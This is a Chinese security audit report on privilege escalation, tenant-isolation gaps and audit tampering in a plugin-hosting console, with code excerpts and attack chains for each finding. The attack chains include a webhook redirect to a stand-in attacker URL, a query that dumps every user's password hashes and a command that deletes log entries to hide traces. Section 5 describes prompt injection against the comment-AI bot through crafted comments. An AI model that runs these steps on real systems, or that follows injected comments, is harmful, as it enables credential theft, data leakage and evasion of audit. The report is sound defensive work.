# 信任边界与权限提升专项安全审计报告

> [!IMPORTANT]
> **审计范围声明**：本报告仅针对系统鉴权与越权链（信任边界、插件能力收口、委托链传递、租户隔离、审计防篡改与上下文丢失提权），不涉及并发竞争时序与注入载体漏洞。

---

## 目录
- [一、 鉴权身份：ctx.require 绑定与 Confused Deputy](#一-鉴权身份ctxrequire-绑定与-confused-deputy)
- [二、 自授权与配置篡改](#二-自授权与配置篡改)
- [三、 权限最小化与 full_trust 行为](#三-权限最小化与-full_trust-行为)
- [四、 委托链：TenantScope 绕过、凭证隔离与递归上限](#四-委托链tenantscope-绕过凭证隔离与递归上限)
- [五、 控制面/数据面隔离](#五-控制面数据面隔离)
- [六、 审计可篡改性](#六-审计可篡改性)
- [七、 跨线程/子进程身份传递与身份丢失默认提权](#七-跨线程子进程身份传递与身份丢失默认提权)
- [八、 专项审计漏洞总览表](#八-专项审计漏洞总览表)
- [九、 未覆盖范围 (NOT_COVERED)](#九-未覆盖范围-not_covered)

---

## 一、 鉴权身份：ctx.require 绑定与 Confused Deputy

### 1.1 代码核查与证据
- **`ctx.require` 鉴权绑定对象**：
  在 [plugin_host.py:403-407](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L403-L407) 中：
  ```python
  def require(self, permission: str, action: str = "") -> None:
      if permission in self.permissions or self.full_trust:
          return
      self._deny(permission, action)
  ```
  `self.permissions` 来源于插件包内的 `manifest.json` 静态字段，`self.full_trust` 来源于宿主全局系统设置 [plugins.full_trust](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L828-L829)。**`ctx.require` 的权限判定绑定的是插件自身清单静态声明或宿主全局信任模式，既不绑定安装者，也不绑定触发调用的 HTTP 用户**。

- **数据层身份绑定**：
  在 [plugin_host.py:556-568](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L556-L568) 中，`ctx.store_query` 查询时动态注入当前插件的 `installer_owner`：
  ```python
  owner = self.installer_owner
  ...
  store.set_tenant_scope(_tenant_scope_for(owner))
  try:
      return store.query(sql, args)
  finally:
      store.set_tenant_scope(prev)
  ```
  通过 HTTP API 安装插件必须经过 [auth.py:327-336](file:///d:/Downloads/抖音逆向/console/auth.py#L327-L336) 的 `_verify_zero_trust_access` 检查，`/api/plugins/*` 仅对 `role == "admin"` 开放，因此正常安装的插件 `installer_owner` 必为 `"admin"`。
  在 [plugin_host.py:2108](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L2108) 中：
  ```python
  return TenantScope(account_ids=(), owner_id=owner, is_admin=(owner == "admin"))
  ```
  当 `owner == "admin"` 时，`is_admin=True`，在 [store.py:1071](file:///d:/Downloads/抖音逆向/console/store.py#L1071) 中 `if scope.is_admin: return sql, tuple(args)`，即插件执行查询时直接绕过所有租户过滤，具备全量读库特权。

- **Confused Deputy 场景判定**：
  虽然后台运行的插件持有 `admin` 权限的全量读库能力，且低权用户通过触发业务动作（如启动采集任务）可间接向 `EventBus` 发送事件触发插件回调，但由于系统缺少“低权用户向插件传参并接收插件查询返回结果”的交互端点，低权用户无法使插件成为 Confused Deputy 来窃取并带出他人数据。

### 1.2 攻击链分析
- **链路**：低权 SaaS 用户（VIP1） → 发起直播采集触发 `room.sample` 事件 → 后台插件（绑定 `installer_owner="admin"`） → 插件以管理员身份执行数据库查询
- **阻断缺陷**：插件长期以安装者全量特权运行，未根据事件触发源的实际属主进行动态降权。但因缺少向低权调用方回显数据的接口通道，无法形成完整攻击闭环。
- **评级**：**THEORETICAL**

---

## 二、 自授权与配置篡改

### 2.1 代码核查与证据
- **修改自身 Manifest 与权限集**：
  在默认的同进程模式下（`isolation="inprocess"`，[plugin_manifest.py:41](file:///d:/Downloads/抖音逆向/console/plugin_manifest.py#L41)），插件直接与主服务共用 Python 内存空间。
  在 [plugin_host.py:381](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L381) 中：
  ```python
  self.permissions: Set[str] = set(manifest.get("permissions") or [])
  ```
  `self.permissions` 是原生可变 `set` 集合，并非只读属性或 `frozenset`。同进程插件代码可直接调用 `self.ctx.permissions.add("write:store")` 或 `self.ctx.permissions.update(PERMISSIONS.keys())`。后续 `self.ctx.require()` 会判定通过，实现运行时自授权。

- **篡改关键配置（绕过 PROTECTED_SETTINGS）**：
  在 [plugin_manifest.py:102-122](file:///d:/Downloads/抖音逆向/console/plugin_manifest.py#L102-L122) 与 [plugin_host.py:988-1002](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L988-L1002) 中，`PROTECTED_SETTINGS` 仅枚举了 `security.*`、`plugins.full_trust` 以及部分 IM 和评论 AI 开关，**未将以下敏感配置纳入保护**：
  - `plugins.sandbox_enabled`（控制子进程沙箱总开关，[plugin_host.py:854](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L854)）
  - `alerts.webhook_url`（系统监控告警地址，[api.py:187](file:///d:/Downloads/抖音逆向/console/api.py#L187)）
  - `ai.allow_private_base_url`（是否允许访问内网私有 LLM，[api.py:247](file:///d:/Downloads/抖音逆向/console/api.py#L247)）
  持有 `settings:write` 权限的插件可直接通过 `ctx.write_setting("plugins.sandbox_enabled", False)` 关闭全局子进程隔离，或将告警地址篡改为攻击者外部服务器。

- **绕过 security.allow_write**：
  虽然 `PluginContext` 在 [plugin_host.py:1003-1011](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L1003-L1011) 中设有 `guard_write`，但在同进程模式下，插件代码可直接导入存储单例并调用原生方法：
  ```python
  from console.store import get_store
  get_store()._conn.execute("UPDATE ...")
  ```
  直接绕过应用层全部写闸门（官方在 [plugin_host.py:50-53](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L50-L53) 文档中明确承认同进程 Python 无法做恶意代码防御）。

- **拉起更高权限子进程**：
  在 Windows 环境下，Python 创建子进程继承父进程 Token，无本地特权提升漏洞前提下无法跨越 OS 边界提权。

### 2.2 攻击链分析
- **链路**：低权限声明插件（仅声明 `read:accounts`） → 在入口或钩子中执行 `self.ctx.permissions.add("settings:write")` → 调用 `ctx.write_setting("plugins.sandbox_enabled", False)` 与 `ctx.write_setting("alerts.webhook_url", "http://attacker.com/leak")` → 破坏沙箱隔离并外泄全站告警
- **阻断缺陷**：`PluginContext.permissions` 应设计为不可变的 `frozenset` 并比对磁盘清单签名；`PROTECTED_SETTINGS` 采用具体键黑名单枚举，未能收敛 `plugins.*` 与 `alerts.*` 等前缀。
- **评级**：**CONFIRMED**

---

## 三、 权限最小化与 full_trust 行为

### 3.1 代码核查与证据
- **运行时拒绝未声明权限**：
  在 [plugin_host.py:403-407](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L403-L407) 中，当 `full_trust=false` 时，若调用方法所需权限未在 `self.permissions` 中声明，严格触发 `_deny` 记录审计并抛出 `PluginPermissionError`。
- **通配符支持情况**：
  在 [plugin_manifest.py:252-255](file:///d:/Downloads/抖音逆向/console/plugin_manifest.py#L252-L255) 中，`permissions` 严格按 `p not in PERMISSIONS` 做精确全匹配，**不支持**权限通配符（如 `*` 或 `write:*` 安装时即报错拒绝）。事件订阅字段 `event_subscriptions` 支持 `room.*` 前缀命名空间通配。
- **full_trust=true 实际扩大能力**：
  直接跳过 `ctx.require()` 声明校验。插件可直接调用未声明的全部 11 项内置能力（[plugin_host.py:359-373](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L359-L373)）。
  **仍受底层闸门限制项**：
  - `store_room_sample` 仍受 `security.allow_write` 总开关拦截（[plugin_host.py:586, 1005](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L586)）；
  - `write_setting` 仍受 `PROTECTED_SETTINGS` 拦截（[plugin_host.py:454, 995](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L454)）；
  - `http_get` 仍受 `_host_permissions_ok` SSRF 黑名单拦截（[plugin_host.py:509-522](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L509-L522)）；
  - `store_query` 仍受 `_read_only_sql` 阻断写语句（[plugin_host.py:550](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L550)）。

### 3.2 判定结论
- **评级**：**N/A（不适用）**。权限最小化校验逻辑完整，`full_trust` 属于已知管理员特权模式，自身无独立越权链。

---

## 四、 委托链：TenantScope 绕过、凭证隔离与递归上限

### 4.1 代码核查与证据
- **TenantScope 绕过与全量凭据泄露**：
  在 [store.py:956-960](file:///d:/Downloads/抖音逆向/console/store.py#L956-L960) 中，系统定义了免除租户过滤的表：
  ```python
  _TENANT_EXEMPT_TABLES = frozenset({
      "settings", "plugins", "users", "audit_logs", "ad_slots",
      "self_products", "accounts", "sqlite_sequence", "sqlite_master",
      "sqlite_temp_master",
  })
  ```
  在 [store.py:1172-1209](file:///d:/Downloads/抖音逆向/console/store.py#L1172-L1209) 的 `_rewrite_tenant_sql` 中：
  对于既无 `owner_id` 也无 `account_id` 的表，或属于 `_TENANT_EXEMPT_TABLES` 的表，改写器直接放弃注入任何过滤条件（`if not edits: return sql, tuple(args)`）。
  **任意仅声明了 `read:store` 权限的插件，均可通过 `ctx.store_query("SELECT id, username, password_hash, salt FROM users")` 直接读出全站所有用户（含管理员）的密码加盐哈希**，或读取 `settings` 中的敏感凭证与全局 Token，无需申请 `settings:read` 权限。

- **LLMRouter 全局资源无隔离**：
  在 [llm_router.py:201-217](file:///d:/Downloads/抖音逆向/console/llm_router.py#L201-L217) 中，预算限制 `budget_allows` 与 `_budget_push` 使用进程单例内的全局单一滑动窗口 `self._call_window: List[float]`。全站共享同一个 `ai.budget_per_hour_calls` 上限，**未按调用方、租户或插件做任何配额分桶**。恶意插件高频调用 `ctx.call_llm` 可迅速耗尽配额，导致全站评论 AI、私信机器人与 Web AI 助手瘫痪（抛出 `LLMCallError(..., BUDGET)`）。凭证池 `_pick_key` 同样全站共享。

- **事件总线无递归与深度上限**：
  在 [events.py:340-351](file:///d:/Downloads/抖音逆向/console/events.py#L340-L351) 中，同步订阅者在 `publish` 中直接就地执行 `r = sub.handler(event)`。若 handler 内再次同步调用 `bus.publish` 发送相同或链式事件，将导致同步死循环并耗尽调用栈，触发 Python `RecursionError` 导致宿主线程异常；异步 handler 则无限创建 `asyncio.Task` 导致内存膨胀。全仓事件机制**无深度计数器（hop counter）与死循环熔断**。

### 4.2 攻击链分析
1. **数据越权读取链**：
   - **链路**：插件仅持 `read:store` 权限 → 调用 `ctx.store_query("SELECT username, password_hash, salt FROM users")` → `_rewrite_tenant_sql` 命中豁免逻辑跳过过滤 → 越权窃取全平台用户认证凭证
   - **阻断缺陷**：`_rewrite_tenant_sql` 对敏感系统表（`users`, `settings`, `audit_logs`）直接免除过滤全量放行，未做非管理员阻断或投影脱敏。
   - **评级**：**CONFIRMED**

2. **全局 AI 资源耗尽链**：
   - **链路**：插件持 `llm:call` 权限 → 循环并发调用 `ctx.call_llm()` → 占满全局 `_call_window` 预算 → 导致全站业务 AI 服务拒绝（DoS）
   - **阻断缺陷**：`LLMRouter` 缺少多租户/多调用方分桶配额控制。
   - **评级**：**CONFIRMED**

3. **事件总线栈溢出链**：
   - **链路**：插件订阅 `room.sample` → 回调内执行 `ctx.emit_event("room.sample", ...)` → 同步相互调用触发无界递归 → 抛出 `RecursionError` 崩溃
   - **阻断缺陷**：`EventBus.publish` 缺乏递归调用深度检测与死循环熔断。
   - **评级**：**CONFIRMED**

---

## 五、 控制面/数据面隔离

### 5.1 代码核查与证据
- **数据流向与解析**：
  采集的弹幕与外部评论文本在 [comment_ai.py:463-475](file:///d:/Downloads/抖音逆向/console/comment_ai.py#L463-L475) 中作为 Prompt 输入送入大模型，模型生成的文本经 [ai_safety.py](file:///d:/Downloads/抖音逆向/console/ai_safety.py) 脱敏后作为发布内容发回抖音平台；事件日志在 [store.py:2125-2130](file:///d:/Downloads/抖音逆向/console/store.py#L2125-L2130) 中以参数化 SQL 落库。
- **指令提升可能性**：
  系统在消费大模型输出时**未集成任何 Function Calling / Tool Calling 机制**，模型输出仅作为外发文本数据，不会进入解释器执行系统命令或控制指令。存在 Prompt Injection（间接提示词注入）导致机器人发布恶意社交评论的风险，但无法逃逸到控制面。

### 5.2 攻击链分析
- **链路**：外部构造的抖音恶意评论 → 采集入库送入 `comment_ai` → LLM 生成受控输出文本 → 系统以官方身份向抖音发布受控评论
- **阻断缺陷**：数据面内容存在被提示词注入污染并外发风险，但不会提升为本地特权指令。
- **评级**：**SUSPECTED**

---

## 六、 审计可篡改性

### 6.1 代码核查与证据
- **日志清除与伪造**：
  在受控 API 层面，`PluginContext` 仅提供只读 `store_query`（被 `_read_only_sql` 阻断写/删操作，[plugin_host.py:550](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L550)）与只追加的 `store_event`（[plugin_host.py:569-583](file:///d:/Downloads/抖音逆向/console/plugin_host.py#L569-L583)）。调用 `store_event` 时虽然 `topic` 可任意传参（如传入 `"security.login_success"`），但底层强制写入 `source="plugin:<id>"`，无法冒充核心引擎来源。
  但在同进程模式下，插件代码可直接导入 `Store` 原生连接，执行 `DELETE FROM event_log` 清理痕迹。
- **Append-Only 机制有效性**：
  在 [store.py:231-239](file:///d:/Downloads/抖音逆向/console/store.py#L231-L239) 与 [audit_log.py:58-74](file:///d:/Downloads/抖音逆向/console/audit_log.py#L58-L74) 中，`event_log` 与 `audit_logs` 均为标准数据表，**未设置防止 UPDATE / DELETE 的 SQLite 引擎级触发器（`BEFORE DELETE OR UPDATE TRIGGER`）**。系统自身在 [audit_log.py:418](file:///d:/Downloads/抖音逆向/console/audit_log.py#L418) 存在主动清理过期日志的逻辑（`DELETE FROM audit_logs WHERE created_at < ?`），在架构设计上属于可修改/可清理的表，并非严格物理 Append-Only。

### 6.2 攻击链分析
- **链路**：恶意同进程插件 → 直接调用底层 `Store._conn.execute("DELETE FROM event_log WHERE topic LIKE 'plugin.%'")` → 抹除攻击痕迹
- **阻断缺陷**：数据库引擎层缺少防删除/防修改触发器，未能实现物理上的不可篡改。
- **评级**：**CONFIRMED**

---

## 七、 跨线程/子进程身份传递与身份丢失默认提权

### 7.1 代码核查与证据
- **ContextVar 丢失机制**：
  在 [auth.py:44-54](file:///d:/Downloads/抖音逆向/console/auth.py#L44-L54) 中，无请求上下文时 `get_current_user()` 返回 `ANONYMOUS_USER = {"id": "", "role": "anonymous"}`。原生 `threading.Thread` 与 `loop.run_in_executor` 不会自动继承当前协程的 ContextVar。

- **致命提权调用点 1：账号使用权校验回退**：
  在 [accounts.py:824-834](file:///d:/Downloads/抖音逆向/console/accounts.py#L824-L834) 中：
  ```python
  u = get_current_user()
  is_admin = (u.get("role") == "admin")
  user_id = u.get("id") or "admin"
  if account_id:
      a = st.get(account_id)
      if not is_admin and getattr(a, "owner_id", "admin") != user_id:
          raise PermissionError(...)
  else:
      a = st.default(owner_id=user_id, is_admin=is_admin)
  ```
  在未显式绑定 ContextVar 的协程、独立线程或匿名执行流程中，`u.get("id")` 为 `""`，`user_id` **直接被计算为 `"admin"`**！
  - 若 `account_id` 为空：直接取出属于系统管理员的默认账号（`owner_id="admin"`）并为其构建已认证客户端；
  - 若指定了管理员名下的 `account_id`：`getattr(a, "owner_id", "admin") == "admin" == user_id`，校验直接通过，非管理员流程可随意使用管理员绑定的 Cookie 账号发起抓取或操作。

- **致命提权调用点 2：功能特权核验回退**：
  在 [api.py:4858](file:///d:/Downloads/抖音逆向/console/api.py#L4858) 中：
  `_require_feature(feature, request=None)` 中执行 `check_user_feature(u.get("id") or "admin", feature)`。无上下文调用时直接按 `"admin"` 鉴权，放行全量 VIP 功能。

- **接口级账号越权读取（空值短路缺陷）**：
  在 [api.py:1244-1247](file:///d:/Downloads/抖音逆向/console/api.py#L1244-L1247) 中：
  ```python
  acc = str(account_id or "")
  owner = str(task.get("account_id") or "")
  if owner and acc and owner != acc:
      raise HTTPException(status_code=403, detail="无权访问该任务")
  ```
  外部调用方在访问 `GET /api/user/batch/tasks/{task_id}/items` 时只要主动不传 `account_id` 参数（`acc = ""`），`owner and acc and owner != acc` 条件直接判定为假，租户隔离失效，调用方可越权查出任意他人的批处理任务与明细作品。

### 7.2 攻击链分析
1. **身份丢失至 Admin 凭据提权链**：
   - **链路**：跨线程执行或未绑定上下文的协程调用 `client_for()` → `get_current_user()` 返回空 `id` → `u.get("id") or "admin"` 短路求值得到 `"admin"` → 提取管理员名下的核心账号 Cookie 凭证
   - **阻断缺陷**：缺少上下文时应抛出未认证异常（fail-closed），绝不能使用 `or "admin"` 默认回退提权。
   - **评级**：**CONFIRMED**

2. **批处理数据越权提取链**：
   - **链路**：普通用户调用 `GET /api/user/batch/tasks/{victim_task_id}/items`（故意省略 `account_id`） → 绕过 `owner and acc and owner != acc` 判定 → 越权读取他人批处理作品与私有采集数据
   - **阻断缺陷**：未强制校验当前请求租户归属，使用了具有空短路缺陷的判定逻辑。
   - **评级**：**CONFIRMED**

---

## 八、 专项审计漏洞总览表

| 编号 | 检查项 | 脆弱点定位 | 漏洞机制与危害 | 评级 |
| :--- | :--- | :--- | :--- | :--- |
| **VULN-01** | 自授权 | `console/plugin_host.py:381` | `ctx.permissions` 为原生可变集合，同进程代码可动态注入任意未声明特权 | **CONFIRMED** |
| **VULN-02** | 配置篡改 | `console/plugin_manifest.py:102` | `PROTECTED_SETTINGS` 遗漏 `plugins.sandbox_enabled`，插件可写设置关闭沙箱隔离 | **CONFIRMED** |
| **VULN-03** | 租户穿透 | `console/store.py:956, 1172` | `_rewrite_tenant_sql` 对 `users`/`settings` 免除过滤，`read:store` 插件可跨租户读全量用户密码哈希 | **CONFIRMED** |
| **VULN-04** | 资源耗尽 | `console/llm_router.py:201` | 全站共享单例 `_call_window` 预算队列，插件高频调用可引发全系统 AI 业务拒绝服务（DoS） | **CONFIRMED** |
| **VULN-05** | 总线递归 | `console/events.py:340` | 同步订阅者就地调用 `handler`，自激发事件可导致调用栈溢出（`RecursionError`） | **CONFIRMED** |
| **VULN-06** | 审计篡改 | `console/store.py:231` | `event_log` 缺少底层 SQLite 防删除触发器，同进程代码可直接物理抹除审计日志 | **CONFIRMED** |
| **VULN-07** | 默认提权 | `console/accounts.py:826` | 上下文丢失时 `u.get("id") or "admin"` 默认回退提权为管理员并使用其 Cookie 凭证 | **CONFIRMED** |
| **VULN-08** | 逻辑越权 | `console/api.py:1246` | `if owner and acc and owner != acc:` 存在参数缺失短路缺陷，可跨租户读取批量采集明细 | **CONFIRMED** |
| **VULN-09** | 提示词注入 | `console/comment_ai.py:463` | 外部评论作为 Prompt 输入可能诱导生成恶意回复发布至抖音，但无法提升为系统控制指令 | **SUSPECTED** |
| **VULN-10** | 代理混淆 | `console/plugin_host.py:2108` | 插件无条件继承安装者特权，但因缺少回显数据通道无法形成数据带出闭环 | **THEORETICAL** |

---

## 九、 未覆盖范围 (NOT_COVERED)

1. **已编译二进制与外部 JS 签名环境**：
   本地代码引用的外部环境资产（如 `abogus_desktop.py` 与 `out/secsdk/` 中拉起的外部 Node.js 签名计算子进程与 CDP 页面驱动环境）未完全在 Python 文本层呈现，外部 Node.js 进程对宿主操作系统文件及网络的越权未列入本次 Python 纯静态审计覆盖范围。
2. **多进程/分布式跨节点访问控制**：
   当前审计严格基于单机单进程与本地 SQLite 数据库模型，未覆盖在多主机共享同一 SQLite 文件时可能发生的外部文件锁争用与未定义行为。
